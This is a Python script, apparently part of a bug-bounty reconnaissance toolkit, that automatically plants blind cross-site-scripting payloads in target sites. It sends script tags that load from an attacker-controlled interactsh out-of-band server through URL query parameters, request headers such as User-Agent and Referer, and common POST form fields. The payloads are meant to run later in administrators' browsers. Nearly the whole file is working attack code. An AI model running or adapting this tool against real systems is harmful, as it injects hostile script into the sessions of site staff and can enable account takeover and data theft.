#!/usr/bin/env python3
"""Blind-XSS planter — seeds admin-eyeball sinks with OOB payloads.

Unlike reflected-XSS (fires immediately when the app echoes the payload), a
blind-XSS payload fires LATER when a human (support rep, admin, moderator)
views the record in their panel. The payload is a script tag that beacons
back to our self-hosted interactsh — so the callback is both detection AND
the attacker-usable PoC in one shot.

Flow:
  1. For every in-scope parameterised URL (candidate) and every request
     method we probe, request one fresh correlation-id from interactsh,
     format `<script src=//<cid>.oob../></script>` and inject it:
       - GET: into every known query param;
       - HEADERS (always): User-Agent, Referer, X-Forwarded-For, From, Origin
         (these are routinely rendered unescaped inside admin dashboards);
       - POST: a copy of the GET request with the same payload in common
         form param names (name, email, msg, comment, feedback, subject).
     The planted (url, cid, where) tuple is persisted to BlindXssPlant.
  2. (Separate cron) a poller reads interactsh's jsonl output and, for every
     interaction whose unique-id matches a plant, upserts a Finding
     (severity=high, source=xss-blind) with the back-correlated target.

Because detection only happens on CALLBACK (not on reflection), encoded
output never triggers a false positive. The cost is time — a blind-XSS can
fire days after planting.

Env knobs:
  XSS_BLIND_MAX_URLS   candidates per run (default 60)
  XSS_BLIND_RATE       seconds between requests (default 0.4 — polite)
  XSS_BLIND_REPLANT_D  skip targets planted within this many days (default 14)
"""
import argparse
import json
import os
import sys
import time
from datetime import datetime, timedelta
from urllib.parse import quote, urlencode, urlparse, urlsplit, urlunsplit

sys.path.insert(0, "/opt/watch")

import requests  # noqa: E402
import urllib3  # noqa: E402

urllib3.disable_warnings()

from mongoengine import Document  # noqa: E402
from mongoengine.fields import DateTimeField, StringField  # noqa: E402

from database.db import Urls  # noqa: E402
from utils.recon import (  # noqa: E402
    Deadline, env_int, host_of, in_scope, log, scope_index,
)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36")

# Header fields that admin dashboards commonly render unescaped (log viewers,
# "last visitor" widgets, user-agent columns, Referer clickers).
BEACON_HEADERS = ("User-Agent", "Referer", "X-Forwarded-For", "From", "Origin")
POST_FIELDS = ("name", "email", "message", "msg", "comment", "feedback",
               "subject", "body", "description", "note")


class BlindXssPlant(Document):
    """One planted canary. `cid` is the interactsh correlation id (unique-id)
    the server will stamp onto any callback that originates from this payload."""
    program_name = StringField(required=True)
    cid = StringField(required=True, unique=True)
    target = StringField(required=True)    # the URL where we planted
    host = StringField()
    where = StringField()                  # e.g. "query:q", "header:Referer", "post:name"
    method = StringField()                 # GET / POST
    status_code = StringField(default="")
    planted_at = DateTimeField(default=datetime.now)

    meta = {
        "collection": "blind_xss_plants",
        "indexes": [
            {"fields": ["cid"], "unique": True},
            {"fields": ["program_name", "-planted_at"]},
            {"fields": ["target"]},
        ],
    }


def _load_oob():
    for p in ("/opt/watch/config/oob.env", "/etc/bughunt/oob.env"):
        try:
            with open(p) as fh:
                for line in fh:
                    line = line.strip()
                    if "=" in line and not line.startswith("#"):
                        k, v = line.split("=", 1)
                        os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))
            break
        except Exception:
            continue
    srv = os.environ.get("OOB_SERVER", "")
    tok = os.environ.get("OOB_TOKEN", "")
    return srv, tok


POOL_PATH = "/opt/watch/logs/oob/pool.txt"


def _pop_url():
    """Pop one interactsh URL from the pool file (populated by oob_poll_run.py
    sidecar). Returns (cid, beacon) or (None, None) if the pool is empty."""
    try:
        with open(POOL_PATH) as fh:
            urls = [ln.strip() for ln in fh if ln.strip()]
    except OSError:
        return None, None
    if not urls:
        return None, None
    url = urls[0]
    # Rewrite the file without the consumed URL.
    try:
        with open(POOL_PATH + ".tmp", "w") as fh:
            for u in urls[1:]:
                fh.write(u + "\n")
        os.replace(POOL_PATH + ".tmp", POOL_PATH)
    except Exception:
        pass
    # URL in pool is the full subdomain (e.g. "dcan...oob.pouya.xyz").
    # The cid is the LABEL to the left of the OOB domain (interactsh's
    # unique-id in every callback = this label with the correlation-id
    # preamble + nonce).
    cid = url.split(".", 1)[0]
    beacon = f"//{url}:8443/x"
    return cid, beacon


def _payload(beacon):
    # <script src=//cid.oob../></script> — 54 bytes, no quotes needed for
    # shortest possible fit inside admin table columns.
    return f"<script src={beacon}></script>"


def _candidates(index, limit, replant_cutoff, deadline):
    """In-scope parameterised URLs that haven't been planted recently."""
    recently_planted = {p.target for p in BlindXssPlant.objects(planted_at__gte=replant_cutoff)
                        .only("target")}
    seen, out = set(), []
    rows = (Urls.objects(params__ne=[]).only("program_name", "url", "path", "params", "subdomain")
            .no_cache().batch_size(128))
    try:
        for row in rows:
            if deadline.expired() or len(out) >= limit:
                break
            params = sorted({p for p in (row.params or []) if p and " " not in p})
            if not params:
                continue
            url = row.url or ""
            host = host_of(url) or (row.subdomain or "")
            if not host:
                continue
            scopes, oos = index.get(row.program_name, ([], []))
            if not in_scope(host, scopes, oos):
                continue
            sp = urlsplit(url if "://" in url else f"https://{host}{row.path or '/'}")
            base = urlunsplit((sp.scheme or "https", sp.netloc, sp.path or "/", "", ""))
            key = (row.program_name, (sp.netloc + sp.path).lower())
            if key in seen or base in recently_planted:
                continue
            seen.add(key)
            out.append((row.program_name, base, params, host))
    finally:
        if rows._cursor_obj is not None:
            rows._cursor_obj.close()
    return out


def _record(program, cid, target, host, where, method, status):
    try:
        BlindXssPlant(program_name=program, cid=cid, target=target, host=host,
                      where=where, method=method,
                      status_code=str(status) if status else "").save()
    except Exception:
        pass


def _plant_get_query(sess, program, base, params, host, rate, timeout):
    """Inject one payload per param via GET. Each param gets its OWN cid so
    we can trace which param triggered on callback."""
    planted = 0
    for p in params[:5]:
        cid, beacon = _pop_url()
        if not cid:
            return planted  # pool exhausted
        pl = _payload(beacon)
        url = f"{base}?{urlencode({p: pl})}"
        try:
            r = sess.get(url, timeout=timeout, allow_redirects=True, verify=False)
            status = r.status_code
        except Exception:
            status = None
        _record(program, cid, url, host, f"query:{p}", "GET", status)
        planted += 1
        time.sleep(rate)
    return planted


def _plant_headers(sess, program, base, host, rate, timeout):
    """One cid for the headers batch — all BEACON headers share it, since
    admin dashboards usually display headers in the same context anyway."""
    cid, beacon = _pop_url()
    if not cid:
        return 0
    pl = _payload(beacon)
    headers = {h: pl for h in BEACON_HEADERS}
    headers["User-Agent"] = f"{UA} {pl}"
    try:
        r = sess.get(base, headers=headers, timeout=timeout, allow_redirects=True, verify=False)
        status = r.status_code
    except Exception:
        status = None
    _record(program, cid, base, host, "headers:" + ",".join(BEACON_HEADERS), "GET", status)
    time.sleep(rate)
    return 1


def _plant_post(sess, program, base, host, rate, timeout):
    """One cid for a probe POST with all the usual form fields. Many apps
    404 or 405 — that's fine, we're casting a wide net; only a callback
    counts as evidence."""
    cid, beacon = _pop_url()
    if not cid:
        return 0
    pl = _payload(beacon)
    data = {f: pl for f in POST_FIELDS}
    try:
        r = sess.post(base, data=data, timeout=timeout, allow_redirects=True, verify=False)
        status = r.status_code
    except Exception:
        status = None
    _record(program, cid, base, host, "post:" + ",".join(POST_FIELDS), "POST", status)
    time.sleep(rate)
    return 1


def run(max_minutes, max_urls, rate, timeout, replant_days):
    srv, tok = _load_oob()
    if not srv:
        print(json.dumps({"error": "OOB_SERVER not set"}))
        return
    # Pool must exist — the oob-poll sidecar populates it with pre-registered
    # interactsh URLs. Without the sidecar we have no callback-correlated cids.
    if not os.path.exists(POOL_PATH):
        print(json.dumps({"error": f"pool not found at {POOL_PATH} — start oob_poll_run.py first"}))
        return
    deadline = Deadline(max_minutes)
    index = scope_index()
    cutoff = datetime.now() - timedelta(days=replant_days)
    cands = _candidates(index, max_urls, cutoff, deadline)
    log(f"--- Blind-XSS plant: {len(cands)} candidate(s), pool {POOL_PATH}")
    totals = {"candidates": len(cands), "planted": 0, "get_query": 0,
              "headers": 0, "post": 0, "pool_exhausted": False}
    sess = requests.Session()
    sess.headers.update({"Accept": "*/*"})
    for program, base, params, host in cands:
        if deadline.expired():
            break
        try:
            n = _plant_get_query(sess, program, base, params, host, rate, timeout)
            totals["get_query"] += n; totals["planted"] += n
            if n < min(len(params), 5):      # pool ran out mid-plant
                totals["pool_exhausted"] = True; break
        except Exception:
            pass
        if deadline.expired():
            break
        try:
            n = _plant_headers(sess, program, base, host, rate, timeout)
            totals["headers"] += n; totals["planted"] += n
            if n == 0:
                totals["pool_exhausted"] = True; break
        except Exception:
            pass
        if deadline.expired():
            break
        try:
            n = _plant_post(sess, program, base, host, rate, timeout)
            totals["post"] += n; totals["planted"] += n
            if n == 0:
                totals["pool_exhausted"] = True; break
        except Exception:
            pass
    log(f"=== Blind-XSS plant: {totals['planted']} payloads planted across "
        f"{totals['candidates']} candidates (pool_exhausted={totals['pool_exhausted']}) ===")
    return totals


def main():
    ap = argparse.ArgumentParser(description="Blind-XSS planter")
    ap.add_argument("--max-minutes", type=float, default=None)
    ap.add_argument("--max-urls", type=int, default=env_int("XSS_BLIND_MAX_URLS", 60))
    ap.add_argument("--rate", type=float, default=float(os.getenv("XSS_BLIND_RATE", "0.4")))
    ap.add_argument("--timeout", type=int, default=env_int("XSS_BLIND_TIMEOUT", 10))
    ap.add_argument("--replant-days", type=int, default=env_int("XSS_BLIND_REPLANT_D", 14))
    args = ap.parse_args()
    out = run(args.max_minutes, args.max_urls, args.rate, args.timeout, args.replant_days)
    print(json.dumps(out or {}))


if __name__ == "__main__":
    main()
